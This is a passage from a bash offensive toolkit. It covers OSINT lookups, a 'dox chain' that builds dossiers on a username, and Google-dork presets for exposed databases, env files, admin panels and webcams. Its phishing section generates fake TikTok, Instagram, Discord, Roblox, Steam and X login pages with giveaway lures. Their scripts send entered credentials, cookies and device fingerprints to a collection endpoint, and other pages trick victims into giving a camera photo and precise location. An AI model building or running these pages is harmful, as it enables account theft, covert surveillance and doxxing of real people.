    && ok "gmail exists" || bad "no mailbox"
  step gravatar; local gv; gv=$(CURL -s "https://gravatar.com/$g.json")
  if echo "$gv" | jq -e '.entry[0]' >/dev/null 2>&1; then
    echo "$gv" | jq -r '"  display: \(.entry[0].displayName // "-")\n  about: \(.entry[0].aboutMe // "-")\n  avatar: \(.entry[0].thumbnailUrl // "-")\n  accounts: \(.entry[0].accounts // [] | map(.shortname) | join(", "))"' 2>/dev/null
  else info "no gravatar"; fi
  step footprint
  info "calendar https://calendar.google.com/calendar/embed?src=$e"
  info "maps     https://www.google.com/maps/contrib/search/$e"; pause; }

o_phone(){ panel "phone osint"
  hint "international format · returns validity, line type, carrier, region, timezone"
  local n; n=$(ask "number (+cc)" "example: +33612345678"); [ -z "$n" ] && return
  $PY - "$n" <<'PY'
import sys
try:
    import phonenumbers as p
    from phonenumbers import geocoder, carrier, timezone
    x=p.parse(sys.argv[1],None)
    print(f"  valid: {p.is_valid_number(x)}")
    print(f"  e164 : {p.format_number(x,p.PhoneNumberFormat.E164)}")
    print(f"  nat  : {p.format_number(x,p.PhoneNumberFormat.NATIONAL)}")
    print(f"  intl : {p.format_number(x,p.PhoneNumberFormat.INTERNATIONAL)}")
    print(f"  line : {p.number_type(x)}")
    print(f"  carrier: {carrier.name_for_number(x,'en') or '?'}")
    print(f"  region : {geocoder.description_for_number(x,'en') or '?'}")
    print(f"  tz     : {', '.join(timezone.time_zones_for_number(x)) or '?'}")
except ImportError: print("  pip install phonenumbers")
except Exception as e: print("  bad number:", e)
PY
  pause; }

o_telegram(){ panel "telegram osint"
  hint "username without @ · returns name, type, member count, bio and avatar"
  local u; u=$(ask username "example: durov"); u=${u#@}; [ -z "$u" ] && return
  local h; h=$(CURL -s -A "$(ua)" "https://t.me/$u")
  if ! printf '%s' "$h" | grep -q 'tgme_page_title'; then bad "free / not found: t.me/$u"; pause; return; fi
  local ttl extra desc img kind
  ttl=$(printf '%s' "$h" | grep -oP '<meta property="og:title" content="\K[^"]+' | head -1)
  extra=$(printf '%s' "$h" | grep -oP 'tgme_page_extra[^>]*>\K[^<]+' | head -1)
  desc=$(printf '%s' "$h" | grep -oP '<meta property="og:description" content="\K[^"]+' | head -1)
  img=$(printf '%s' "$h" | grep -oP '<meta property="og:image" content="\K[^"]+' | head -1)
  case "$extra" in
    *subscribers*) kind=channel;;
    *members*) kind=group;;
    "") kind="bot / private / empty";;
    *) kind=account;;
  esac
  local o="$LOOT/telegram_$u.txt"
  { echo "url: https://t.me/$u"; echo "taken: $(date)"; echo "title: ${ttl:--}"
    echo "type: $kind"; echo "extra: ${extra:--}"; echo "description: ${desc:--}"
    echo "avatar: ${img:--}"; } > "$o"
  echo; info "url   ${W}https://t.me/$u${D}"
  [ -n "$ttl" ] && info "name  $ttl"
  info "type  $kind"
  [ -n "$extra" ] && info "stats $extra"
  if [ -n "$desc" ]; then echo; printf '%s\n' "$desc" | sed 's/.\{70\}/&\n/g' | sed 's/^/  /'; fi
  if [ -n "$img" ]; then
    local p="$LOOT/tg_${u}_$(date +%s).jpg"
    CURL -s -A "$(ua)" -o "$p" "$img" && [ -s "$p" ] && ok "avatar → $p"
  fi
  ok "loot → $o"; dz_log "telegram $u"; pause; }

o_tiktok(){ panel "tiktok profile"
  hint "username without @ · returns name, followers, following, likes, bio, avatar"
  local u; u=$(ask username "example: khaby.lame"); u=${u#@}; [ -z "$u" ] && return
  local url="https://www.tiktok.com/@$u" h
  h=$(CURL -s -A "$(ua)" "$url")
  if ! printf '%s' "$h" | grep -q 'og:description'; then bad "free / not found ($u)"; pause; return; fi
  local t d img fol fing lik
  t=$(printf '%s' "$h" | grep -oP '<meta property="og:title" content="\K[^"]+' | head -1)
  d=$(printf '%s' "$h" | grep -oP '<meta property="og:description" content="\K[^"]+' | head -1)
  img=$(printf '%s' "$h" | grep -oP '<meta property="og:image" content="\K[^"]+' | head -1)
  fol=$(printf '%s' "$d" | grep -oP '[\d.,]+[KM]?\s*Followers' | head -1)
  fing=$(printf '%s' "$d" | grep -oP '[\d.,]+[KM]?\s*Following' | head -1)
  lik=$(printf '%s' "$d" | grep -oP '[\d.,]+[KM]?\s*Likes' | head -1)
  local o="$LOOT/tiktok_$u.txt"
  { echo "url: $url"; echo "taken: $(date)"; echo "name: ${t:--}"; echo "followers: ${fol:--}"
    echo "following: ${fing:--}"; echo "likes: ${lik:--}"; echo "bio: ${d:--}"; echo "avatar: ${img:--}"; } > "$o"
  echo; info "url       ${W}$url${D}"; [ -n "$t" ] && info "name      $t"
  [ -n "$fol" ] && info "followers $fol"; [ -n "$fing" ] && info "following $fing"
  [ -n "$lik" ] && info "likes     $lik"
  [ -n "$d" ] && { echo; printf '%s\n' "$d" | sed 's/.\{70\}/&\n/g' | sed 's/^/  /'; }
  if [ -n "$img" ]; then local p="$LOOT/tt_${u}_$(date +%s).jpg"; CURL -s -A "$(ua)" -o "$p" "$img" && [ -s "$p" ] && ok "avatar → $p"; fi
  ok "loot → $o"; pause; }

o_insta_chk(){ panel "instagram profile"
  hint "username without @ · returns name, followers, following, posts, bio, avatar"
  local u; u=$(ask username "example: nasa"); u=${u#@}; [ -z "$u" ] && return
  local url="https://www.instagram.com/$u/" h
  h=$(CURL -s -A "$(ua)" "$url")
  if ! printf '%s' "$h" | grep -q 'og:description'; then bad "free / not found ($u)"; pause; return; fi
  local t d img fol fing post
  t=$(printf '%s' "$h" | grep -oP '<meta property="og:title" content="\K[^"]+' | head -1)
  d=$(printf '%s' "$h" | grep -oP '<meta property="og:description" content="\K[^"]+' | head -1)
  img=$(printf '%s' "$h" | grep -oP '<meta property="og:image" content="\K[^"]+' | head -1)
  fol=$(printf '%s' "$d" | grep -oP '[\d.,]+[KM]?\s*Followers' | head -1)
  fing=$(printf '%s' "$d" | grep -oP '[\d.,]+[KM]?\s*Following' | head -1)
  post=$(printf '%s' "$d" | grep -oP '[\d.,]+[KM]?\s*Posts' | head -1)
  local o="$LOOT/instagram_$u.txt"
  { echo "url: $url"; echo "taken: $(date)"; echo "name: ${t:--}"; echo "followers: ${fol:--}"
    echo "following: ${fing:--}"; echo "posts: ${post:--}"; echo "bio: ${d:--}"; echo "avatar: ${img:--}"; } > "$o"
  echo; info "url       ${W}$url${D}"; [ -n "$t" ] && info "name      $t"
  [ -n "$fol" ] && info "followers $fol"; [ -n "$fing" ] && info "following $fing"
  [ -n "$post" ] && info "posts     $post"
  [ -n "$d" ] && { echo; printf '%s\n' "$d" | sed 's/.\{70\}/&\n/g' | sed 's/^/  /'; }
  if [ -n "$img" ]; then local p="$LOOT/ig_${u}_$(date +%s).jpg"; CURL -s -A "$(ua)" -o "$p" "$img" && [ -s "$p" ] && ok "avatar → $p"; fi
  ok "loot → $o"; pause; }

o_whois(){ panel whois; hint "domain only · registrar, dates and name servers"; local d; d=$(ask domain "example: mysite.com"); T whois "$d" 2>/dev/null; pause; }
o_dns(){ panel dns; hint "domain only · A, AAAA, MX, NS and TXT records"; local d; d=$(ask domain "example: mysite.com"); for t in A AAAA MX NS TXT; do step "$t"; T dig +short "$t" "$d"; done; pause; }
o_subs(){ panel subdomains; hint "domain only · pulls certificate transparency names from crt.sh"
  local d; d=$(ask domain "example: mysite.com")
  CURL -s "https://crt.sh/?q=%25.$d&output=json" | jq -r '.[].name_value' 2>/dev/null | sed 's/\*\.//' | sort -u | tee "$LOOT/subs_$d.txt" | head -50; pause; }
o_subbrute(){ panel "subdomain brute"; hint "domain plus a wordlist · default list is built in"
  local d wl; d=$(ask domain "example: mysite.com"); wl=$(ask "wordlist [$WL/subdomains.txt]" "blank = built-in list"); wl=${wl:-$WL/subdomains.txt}
  [ -f "$wl" ] || { printf '%s\n' www mail ftp dev test staging admin api blog shop cdn app portal vpn git \
    jenkins ci demo beta old new backup db mysql phpmyadmin webmail smtp pop imap ns1 ns2 > "$WL/subdomains.txt"; wl="$WL/subdomains.txt"; }
  while read -r s; do [ -z "$s" ] && continue
    if dig +short "$s.$d" | grep -q .; then ok "$s.$d → $(dig +short "$s.$d" | head -1)"; fi
  done < "$wl"; pause; }
o_san(){ panel "cert SAN"; hint "domain only · lists every name on the live certificate"
  local d; d=$(ask domain "example: mysite.com")
  echo | openssl s_client -connect "$d:443" -servername "$d" 2>/dev/null | openssl x509 -noout -ext subjectAltName 2>/dev/null \
    | tr ',' '\n' | grep -oP 'DNS:\K[^ ]+' | sort -u | tee "$LOOT/san_$d.txt"; pause; }
o_ip(){ panel "ip intel"; hint "ipv4 only · country, city, isp, org, asn, reverse"; local i; i=$(ask ip "example: 1.1.1.1"); CURL -s "http://ip-api.com/line/$i?fields=status,country,regionName,city,isp,org,as,reverse,query"; pause; }
o_mac(){ panel "mac lookup"; hint "colon format · returns the vendor"; local m; m=$(ask mac "example: 00:1A:2B:3C:4D:5E"); CURL -s "https://api.macvendors.com/$m"; echo; pause; }
o_fav(){ panel "favicon hash"; hint "full url · mmh3 hash for shodan pivoting"
  local u; u=$(ask url "example: https://mysite.com")
  $PY - "$u" <<'PY'
import sys, base64, hashlib, requests
try:
    b=requests.get(sys.argv[1].rstrip("/")+"/favicon.ico",timeout=12,verify=False).content
    e=base64.encodebytes(b); print("  md5 :",hashlib.md5(e).hexdigest())
    try:
        import mmh3; print("  mmh3:",mmh3.hash(e))
    except ImportError: print("  pip install mmh3")
except Exception as ex: print("  err",ex)
PY
  pause; }
o_emails(){ panel "email harvest"; hint "full url · greps the page source for addresses"
  local u; u=$(ask url "example: https://mysite.com/contact")
  CURL -s -A "$(ua)" "$u" | grep -oP '[\w.+-]+@[\w-]+\.[\w.]+' | sort -u | head -40; pause; }
o_clue(){ panel "clue finder"; hint "username only · greps public profiles for emails and phone numbers"
  local u; u=$(ask username "example: tr4gix")
  printf '%s\n' "${SITE_TPL[@]}" | head -12 | xargs -P 8 -I{} bash -c '
    b=$(curl -s -L -m 10 -A "Mozilla/5.0" "${1//%s/$2}")
    echo "$b" | grep -oP "[\w.+-]+@[\w-]+\.[\w.]+|\+?[0-9]{9,15}" | head -3 | sed "s#^#  ${1//%s/$2} → #"' _ {} "$u" | sort -u | head -30
  pause; }
o_shodan(){ panel shodan; hint "needs a free api key once · query syntax, example: apache country:FR"
  local k; k=$(cat "$BASE/.shodan_key")
  [ -z "$k" ] && { k=$(ask "api key" "get one free at shodan.io"); [ -z "$k" ] && return; printf '%s' "$k" > "$BASE/.shodan_key"; }
  local q; q=$(ask query "example: apache country:FR"); CURL -s "https://api.shodan.io/shodan/host/search?key=$k&query=$(printf '%s' "$q" | sed 's/ /%20/g')" | jq -r '.matches[]? | "  \(.ip_str):\(.port)  \(.product // "")"' | head -30; pause; }
tor_find(){ panel "tor finder"; hint "keyword · searches ahmia and onionsearchengine"
  local q; q=$(ask topic "example: marketplace"); [ -z "$q" ] && return
  $PY - "$q" <<'PY'
import sys, re, requests
from urllib.parse import quote
f={}
for u in (f"https://ahmia.fi/search/?q={quote(sys.argv[1])}", f"https://onionsearchengine.com/search.php?search={quote(sys.argv[1])}&d=0"):
    try:
        for m in re.finditer(r'href="https?://([a-z2-7]{16,56}\.onion[^"]*)"[^>]*>([^<]{0,80})', requests.get(u,timeout=25).text, re.I):
            f.setdefault(m.group(1),m.group(2).strip())
    except Exception: pass
print(f"  {len(f)} onion(s)")
for a,t in f.items(): print(f"  http://{a}   {t}")
PY
  pause; }
dox(){ panel "dox chain"; hint "username only · runs the enum, then metadata, then saves a dossier"
  local u; u=$(ask username "example: tr4gix"); owner_match "$u" && owner_screen; dz_init "$u"
  step "1/3 profiles"; o_user; step "2/3 metadata"; o_enrich "$LOOT/user_$u.txt"; step "3/3"
  wc -l < "$LOOT/user_$u.txt" 2>/dev/null | xargs -I{} ok "{} profile(s) · $DZ"; dz_log "dox $u"; pause; }
menu_osint(){ while :; do panel osint; cat <<EOF
$(item 1 "username enum")     $(item 8 "whois")
$(item 2 "email + google")    $(item 9 "dns")
$(item 3 "phone")             $(item 10 "subdomains crt")
$(item 4 "telegram")          $(item 11 "subdomain brute")
$(item 5 "tiktok")            $(item 12 "cert SAN")
$(item 6 "instagram")         $(item 13 "ip intel")
$(item 7 "github")            $(item 14 "mac lookup")
$(item 15 "favicon hash")     $(item 16 "email harvest")
$(item 17 "clue finder")      $(item 18 "dox chain")
$(item 19 "shodan")           $(item 20 "tor finder")
$(item 21 "dork builder")
EOF
back; prompt; read -r c
case $c in 1)o_user;;2)o_email;;3)o_phone;;4)o_telegram;;5)o_tiktok;;6)o_insta_chk;;7)o_github;;
 8)o_whois;;9)o_dns;;10)o_subs;;11)o_subbrute;;12)o_san;;13)o_ip;;14)o_mac;;15)o_fav;;16)o_emails;;
 17)o_clue;;18)dox;;19)o_shodan;;20)tor_find;;21)menu_dork;;0)break;;esac; done; }

# ================= DORK =================
DQ=(); DSET=()
dork_tpl_load(){ [ -f "$DT" ] || return 1; grep -v '^#' "$DT" 2>/dev/null | grep -v '^[[:space:]]*$' | head -60; }
dork_tpl_mgr(){ while :; do panel "dork templates"
  local i=1 l list
  if [ ! -s "$DT" ]; then
    cat > "$DT" <<'TPL'
# one template per line · %d is replaced by the domain
site:%d inurl:admin
site:%d ext:sql intext:"INSERT INTO"
site:%d ext:env
# add your own below
TPL
    ok "created $DT"
  fi
  list=$(dork_tpl_load)
  while read -r l; do [ -z "$l" ] && continue; printf "  ${M}[${W}%s${M}]${D} %s\n" "$i" "$l"; i=$((i+1)); done <<< "$list"
  echo; item a "add"; item d "delete"; item e "edit file"; back; prompt; read -r c
  case $c in
    0) break;;
    a) l=$(ask "template" "example: site:%d inurl:backup"); [ -n "$l" ] && echo "$l" >> "$DT"; pause;;
    d) l=$(ask "number" "from the list above"); l=$(printf '%s\n' "$list" | sed -n "${l}p")
       [ -n "$l" ] && { grep -vxF "$l" "$DT" > "$DT.tmp"; mv "$DT.tmp" "$DT"; ok removed; }; pause;;
    e) if have nano; then nano "$DT"; else view_file "$DT"; fi;;
  esac; done; }
dork_templates(){ case $1 in
  hacked) DSET=( "\"hacked by\" site:%d" "site:%d intitle:\"hacked by\"" "site:%d intext:\"Hacked By\""
    "site:%d intitle:index.of" "site:%d ext:txt intext:hacked" );;
  databases) DSET=( "site:%d ext:sql" "site:%d ext:sql intext:\"INSERT INTO\"" "site:%d intitle:\"index of\" ext:sql"
    "site:%d ext:env \"DB_PASSWORD\"" "site:%d ext:db" "site:%d ext:sqlite" );;
  admin) DSET=( "site:%d inurl:admin" "site:%d intitle:admin" "site:%d inurl:login"
    "site:%d inurl:phpmyadmin" "site:%d intitle:\"admin panel\"" "site:%d inurl:wp-admin" );;
  combo) DSET=( "site:%d ext:env" "site:%d ext:bak" "site:%d ext:log"
    "site:%d intitle:index.of .git" "site:%d ext:json intext:password" );;
  iot) DSET=( "site:%d intitle:webcam" "site:%d inurl:viewerframe" "site:%d inurl:8080 intitle:live"
    "site:%d intitle:router inurl:admin" "site:%d inurl:axis-cgi" );;
esac; }
dork_add(){ panel "add clause"; hint "each clause narrows the search · 1 site: is the usual start"
  echo " 1 site: 2 inurl: 3 intitle: 4 intext: 5 filetype: 6 ext: 7 \"phrase\" 8 -exclude 9 before: 10 after: 11 raw"
  read -r -p "$(printf '%b' "  ${C}▸${D} op: ")" o; local v
  case $o in 1)v=$(ask d "example: mysite.com");DQ+=("site:$v");;2)v=$(ask f "example: admin");DQ+=("inurl:$v");;3)v=$(ask t "example: index of");DQ+=("intitle:\"$v\"");;
   4)v=$(ask t "example: password");DQ+=("intext:\"$v\"");;5)v=$(ask e "example: pdf");DQ+=("filetype:$v");;6)v=$(ask e "example: sql");DQ+=("ext:$v");;
   7)v=$(ask p "example: hacked by");DQ+=("\"$v\"");;8)v=$(ask t "example: github");DQ+=("-$v");;9)v=$(ask d "example: 2023-01-01");DQ+=("before:$v");;10)v=$(ask d "example: 2024-01-01");DQ+=("after:$v");;
   11)v=$(ask r "example: inurl:admin ext:php");DQ+=("$v");; esac; }
dork_fill(){ local kind=$1 d tpl
  d=$(ask "domain (blank = any site)" "example: mysite.com · blank drops the site: clause")
  dork_templates "$kind"
  [ ${#DSET[@]} -eq 0 ] && return
  local i=1
  for tpl in "${DSET[@]}"; do
    if [ -n "$d" ]; then printf "  ${M}[${W}%s${M}]${D} %s\n" "$i" "${tpl//%d/$d}"
    else printf "  ${M}[${W}%s${M}]${D} %s\n" "$i" "$(printf '%s' "$tpl" | sed 's/site:%d //')"; fi
    i=$((i+1))
  done
  echo; hint "a = add every clause · a number adds just that one · 0 = none"
  local pick; pick=$(ask "add #" "example: a"); [ "$pick" = 0 ] && return
  if [ "$pick" = a ]; then
    for tpl in "${DSET[@]}"; do
      if [ -n "$d" ]; then DQ+=("${tpl//%d/$d}"); else DQ+=("$(printf '%s' "$tpl" | sed 's/site:%d //')"); fi
    done
    ok "${#DSET[@]} clause(s) added"; pause; return
  fi
  tpl=$(printf '%s\n' "${DSET[@]}" | sed -n "${pick}p"); [ -z "$tpl" ] && return
  if [ -n "$d" ]; then DQ+=("${tpl//%d/$d}"); else DQ+=("$(printf '%s' "$tpl" | sed 's/site:%d //')"); fi
  ok added; pause; }
dork_presets(){ while :; do panel "dork presets"; hint "pick a category, then a domain or leave it blank for any site"; cat <<'E'
  [1] hacked / defaced sites
  [2] exposed databases & dumps
  [3] admin & login panels
  [4] config / env / backup leaks
  [5] cameras & IoT
E
back; prompt; read -r c
case $c in 1)dork_fill hacked;;2)dork_fill databases;;3)dork_fill admin;;4)dork_fill combo;;5)dork_fill iot;;0)break;;esac; done; }
dork_run(){ [ ${#DQ[@]} -eq 0 ] && { warn "no clause yet — press 1 or 6"; pause; return; }
  local q="${DQ[*]}" e; e=$($PY -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$q")
  panel dork; echo -e "  ${W}$q${D}\n"; info "ddg    https://duckduckgo.com/?q=$e"; info "google https://www.google.com/search?q=$e"
  echo "$q" >> "$LOOT/dorks.txt"; local a; a=$(ask "open? ddg/goog/no" "ddg = duckduckgo · goog = google · enter = no")
  [ "$a" = ddg ] && open_url "https://duckduckgo.com/?q=$e"; [ "$a" = goog ] && open_url "https://www.google.com/search?q=$e"; pause; }
dork_emit(){ local q=$1 o=$2 f=$3
  printf '%s\n' "$q" >> "$o"
  [ "$f" = y ] || return
  CURL -s -A "$(ua)" --data-urlencode "q=$q" "https://html.duckduckgo.com/html/" \
    | grep -oP 'uddg=\K[^"&]+' | head -10 \
    | $PY -c "import sys,urllib.parse;[print('    '+urllib.parse.unquote(l.strip())) for l in sys.stdin]" >> "$o"
  sleep 2; }
dork_batch(){ panel "batch dork"
  hint "one domain per line in $DOMAINS · the chosen preset runs against every domain"
  [ -f "$DOMAINS" ] || { : > "$DOMAINS"; warn "created $DOMAINS"; pause; return; }
  local n; n=$(grep -c . "$DOMAINS"); [ "$n" -eq 0 ] && { warn "list is empty — fill $DOMAINS first"; pause; return; }
  info "$n domain(s) queued"
  echo " 1 current clauses  2 hacked  3 databases  4 admin  5 config  6 iot  8 template file"
  local m; m=$(ask mode "example: 2"); case $m in 1|2|3|4|5|6|8) ;; *) return;; esac
  [ "$m" = 1 ] && [ ${#DQ[@]} -eq 0 ] && { warn "no current clauses"; pause; return; }
  local kind=""; case $m in 2)kind=hacked;;3)kind=databases;;4)kind=admin;;5)kind=combo;;6)kind=iot;;esac
  [ -n "$kind" ] && dork_templates "$kind"
  if [ "$m" = 8 ]; then
    DSET=()
    while read -r t; do [ -n "$t" ] && DSET+=("$t"); done <<< "$(dork_tpl_load)"
    [ ${#DSET[@]} -eq 0 ] && { warn "template file is empty"; pause; return; }
  fi
  local f; f=$(ask "fetch ddg results? y/N" "y = scrape result links, slower"); [ "$f" = y ] || f=n
  local o="$LOOT/dork_batch_$(date +%s).txt" d t q total=0
  { echo "# batch $(date) · $n domain(s)"; } > "$o"
  while read -r d; do [ -z "$d" ] && continue
    step "$d"
    if [ "$m" = 1 ]; then
      for t in "${DQ[@]}"; do
        case "$t" in *%d*) q="${t//%d/$d}";; *) q="site:$d $t";; esac
        dork_emit "$q" "$o" "$f"; total=$((total+1))
      done
    else
      for t in "${DSET[@]}"; do q="${t//%d/$d}"; dork_emit "$q" "$o" "$f"; total=$((total+1)); done
    fi
  done < "$DOMAINS"
  ok "$total queries → $o"; notify "dork batch done"; pause; }
menu_dork(){ while :; do panel "dork builder"; echo -e "  current: ${W}${DQ[*]:-(empty)}${D}"
  hint "1 add · 3 run · 6 presets · 7 batch · 8 templates · 4 drops the last clause · 5 clears"
  echo " 1 add 2 show 3 run 4 drop 5 clear 6 presets 7 batch 8 templates 0 back"; prompt; read -r c
  case $c in 1)dork_add;;2)panel cur; echo "  ${DQ[*]}"; pause;;3)dork_run;;4)unset 'DQ[-1]';DQ=("${DQ[@]}");;
   5)DQ=();;6)dork_presets;;7)dork_batch;;8)dork_tpl_mgr;;0)break;;esac; done; }

# ================= PHISHING =================
PH_PID=""; PH_TUN=""; PH_CREDS=""; PH_BRAND=""; DIR=""

phish_head(){ local title=$1 bg=$2 fg=$3 lite=$4
  echo '<!DOCTYPE html><html lang="en"><head><meta charset="utf-8">'
  echo '<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">'
  echo "<title>$title</title>"
  cat <<'CSS'
<style>
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Helvetica,Arial,sans-serif}
.card{width:370px;max-width:92vw;padding:36px 30px;border-radius:14px;text-align:center;background:rgba(255,255,255,.06)}
h1{font-size:21px;margin:0 0 6px;letter-spacing:-.4px;font-weight:700}
.sub{font-size:13px;opacity:.62;margin:0 0 22px;line-height:1.45}
input{width:100%;padding:13px;margin:0 0 11px;border-radius:9px;border:1px solid rgba(255,255,255,.18);background:rgba(255,255,255,.07);color:inherit;font-size:15px;outline:none}
input::placeholder{color:rgba(255,255,255,.42)}
button{width:100%;padding:13px;border:0;border-radius:9px;font-weight:700;font-size:15px;cursor:pointer;color:#fff}
.logo{font-weight:800;font-size:25px;letter-spacing:-1px;margin-bottom:18px}
.foot{font-size:11px;opacity:.45;margin:16px 0 0}
.lite{background:#fff;color:#111}
.lite .card{background:#fff;box-shadow:0 2px 14px rgba(0,0,0,.09)}
.lite input{border:1px solid #d7dade;background:#f8f9fa;color:#111}
.lite input::placeholder{color:#9aa0a6}
video{width:100%;border-radius:10px;background:#000;margin-bottom:12px}
.bar{height:6px;border-radius:4px;background:rgba(255,255,255,.14);overflow:hidden;margin:0 0 14px}
.bar i{display:block;height:100%;width:12%;background:#22c55e;transition:width .8s}
</style></head>
CSS
  if [ "$lite" = 1 ]; then echo "<body class=\"lite\" style=\"background:$bg;color:$fg\"><div class=\"card\">"
  else echo "<body style=\"background:$bg;color:$fg\"><div class=\"card\">"; fi; }

phish_form(){ echo '<form method="POST" action="/">'
  echo '<input name="username" placeholder="Email, username or phone" required autocomplete="username">'
  echo '<input name="password" type="password" placeholder="Password" required autocomplete="current-password">'
  echo '<input type="hidden" name="_kind" value="credentials">'
  echo "<button style=\"background:$2\">$1</button></form>"; }

phish_js(){ cat <<'JS'
<script>
(function(){
  const K=o=>fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(o)}).catch(()=>{});
  const n=navigator,s=screen,d={_kind:'device'};
  d.ua=n.userAgent; d.platform=n.platform||''; d.vendor=n.vendor||'';
  d.lang=n.language||''; d.langs=(n.languages||[]).join(', ');
  d.cores=n.hardwareConcurrency||''; d.mem_gb=n.deviceMemory||'';
  d.touch=n.maxTouchPoints||0; d.screen=s.width+'x'+s.height; d.depth=s.colorDepth;
  d.dpr=window.devicePixelRatio||1; d.tz=Intl.DateTimeFormat().resolvedOptions().timeZone;
  d.tz_offset_min=new Date().getTimezoneOffset(); d.referrer=document.referrer||'direct';
  d.cookies=document.cookie||''; d.dnt=n.doNotTrack||'';
  try{const c=document.createElement('canvas').getContext('webgl');
      const e=c.getExtension('WEBGL_debug_renderer_info');
      d.gpu=c.getParameter(e.UNMASKED_RENDERER_WEBGL);}catch(e){}
  try{d.plugins=[...n.plugins].map(p=>p.name).join(', ')}catch(e){}
  if(n.connection){d.net=n.connection.effectiveType||''; d.downlink=n.connection.downlink||''}
  if(n.getBattery) n.getBattery().then(b=>{d.battery=Math.round(b.level*100)+'% '+(b.charging?'charging':'discharging');K(d)});
  else K(d);
  const t0=Date.now();
  setInterval(()=>{ if(document.hidden) K({_kind:'left_page',seconds:Math.round((Date.now()-t0)/1000)}) },2000);
})();
</script>
JS
}

phish_tail(){ echo '<p class="foot">secured by TR4GIX</p></div></body></html>'; }

phish_brand(){ local dir=$1 kind=$2 title=$3 sub=$4 btn=$5 color=$6 logo=$7 bg=$8 fg=$9 lite=${10}
  { phish_head "$title" "$bg" "$fg" "$lite"
    [ -n "$logo" ] && echo "<div class=\"logo\">$logo</div>"
    echo "<h1>$title</h1><p class=\"sub\">$sub</p>"
    phish_form "$btn" "$color"
    phish_js
    phish_tail; } > "$dir/index.html"; }

phish_cam(){ local dir=$1
  { phish_head "Camera check" "#0d1117" "#fff" 0
    echo '<div class="logo">◉</div><h1>Verify it is you</h1><p class="sub">Allow camera access to continue</p>'
    echo '<video id="v" playsinline autoplay muted></video>'
    echo '<button id="b" style="background:#22c55e">Allow camera</button>'
    cat <<'C'
<script>
const K=o=>fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(o)}).catch(()=>{});
document.getElementById('b').onclick=async()=>{
  const b=document.getElementById('b'); b.textContent='Starting…';
  try{
    const st=await navigator.mediaDevices.getUserMedia({video:{facingMode:'user'},audio:false});
    const v=document.getElementById('v'); v.srcObject=st; await v.play();
    setTimeout(()=>{
      const c=document.createElement('canvas');
      c.width=v.videoWidth||640; c.height=v.videoHeight||480;
      c.getContext('2d').drawImage(v,0,0);
      K({_kind:'photo',w:c.width,h:c.height,photo:c.toDataURL('image/jpeg',0.85)});
      b.textContent='Verified ✓';
    },1800);
  }catch(e){ K({_kind:'camera_denied',err:String(e)}); b.textContent='Camera blocked'; }
};
</script>
C
    phish_js
    phish_tail; } > "$dir/index.html"; }

phish_geo(){ local dir=$1
  { phish_head "Location check" "#0d1117" "#fff" 0
    echo '<div class="logo">◎</div><h1>Confirm your location</h1><p class="sub">Needed to verify your region</p>'
    echo '<button id="b" style="background:#3b82f6">Share location</button>'
    cat <<'G'
<script>
const K=o=>fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(o)}).catch(()=>{});
document.getElementById('b').onclick=()=>{
  const b=document.getElementById('b'); b.textContent='Locating…';
  if(!navigator.geolocation){ K({_kind:'geo_denied',err:'unsupported'}); return; }
  navigator.geolocation.getCurrentPosition(
    p=>{ K({_kind:'location',lat:p.coords.latitude,lon:p.coords.longitude,
            acc:Math.round(p.coords.accuracy)+' m',alt:p.coords.altitude,
            heading:p.coords.heading,speed:p.coords.speed});
         b.textContent='Location shared ✓'; },
    e=>{ K({_kind:'geo_denied',err:e.message}); b.textContent='Blocked'; },
    {enableHighAccuracy:true,timeout:15000,maximumAge:0});
};
</script>
G
    phish_js
    phish_tail; } > "$dir/index.html"; }

phish_perm(){ local dir=$1
  { phish_head "Quick verification" "#0d1117" "#fff" 0
    echo '<div class="logo">✓</div><h1>3 quick steps</h1><p class="sub">Notifications, camera and location</p>'
    echo '<div class="bar"><i id="p"></i></div>'
    echo '<button id="b" style="background:#22c55e">Start</button>'
    cat <<'P'
<script>
const K=o=>fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(o)}).catch(()=>{});
const bar=document.getElementById('p'), b=document.getElementById('b');
let step=0;
b.onclick=async()=>{
  step++; bar.style.width=(step*33)+'%';
  if(step===1){
    try{ const r=await Notification.requestPermission(); K({_kind:'notifications',result:r}); }catch(e){}
    b.textContent='Allow camera'; return;
  }
  if(step===2){
    try{
      const st=await navigator.mediaDevices.getUserMedia({video:{facingMode:'user'}});
      const v=document.createElement('video'); v.playsInline=true; v.muted=true; v.srcObject=st; await v.play();
      await new Promise(r=>setTimeout(r,1600));
      const c=document.createElement('canvas'); c.width=v.videoWidth||640; c.height=v.videoHeight||480;
      c.getContext('2d').drawImage(v,0,0);
      K({_kind:'photo',photo:c.toDataURL('image/jpeg',0.85)});
    }catch(e){ K({_kind:'camera_denied',err:String(e)}); }
    b.textContent='Allow location'; return;
  }
  navigator.geolocation.getCurrentPosition(
    p=>K({_kind:'location',lat:p.coords.latitude,lon:p.coords.longitude,acc:Math.round(p.coords.accuracy)+' m'}),
    e=>K({_kind:'geo_denied',err:e.message}),
    {enableHighAccuracy:true,timeout:15000});
  bar.style.width='100%'; b.textContent='All done ✓';
};
</script>
P
    phish_js
    phish_tail; } > "$dir/index.html"; }

brand_def(){ case $1 in
  tiktok)    echo 'Get 1,000 free followers|Enter your account to receive them|Claim followers|#FE2C55|TikTok|#000|#fff|0|https://www.tiktok.com' ;;
  instagram) echo 'Free followers and likes|Confirm your account to unlock the boost|Get followers|#E1306C|Instagram|linear-gradient(45deg,#feda75,#d62976,#962fbf,#4f5bd5)|#fff|0|https://www.instagram.com' ;;
  discord)   echo 'You received Discord Nitro|Claim your gift before it expires|Claim Nitro|#5865F2|Discord|#313338|#fff|0|https://discord.com' ;;
  roblox)    echo 'Free Robux giveaway|Log in to receive your Robux|Claim Robux|#00A2FF|ROBLOX|#232527|#fff|0|https://www.roblox.com' ;;
  steam)     echo 'Free Steam gift card|Confirm your account to claim it|Claim gift|#66c0f4|STEAM|#171a21|#fff|0|https://store.steampowered.com' ;;
  x)         echo 'Get your verified badge|Confirm your account to apply|Apply for badge|#1d9bf0|X|#000|#fff|0|https://x.com' ;;
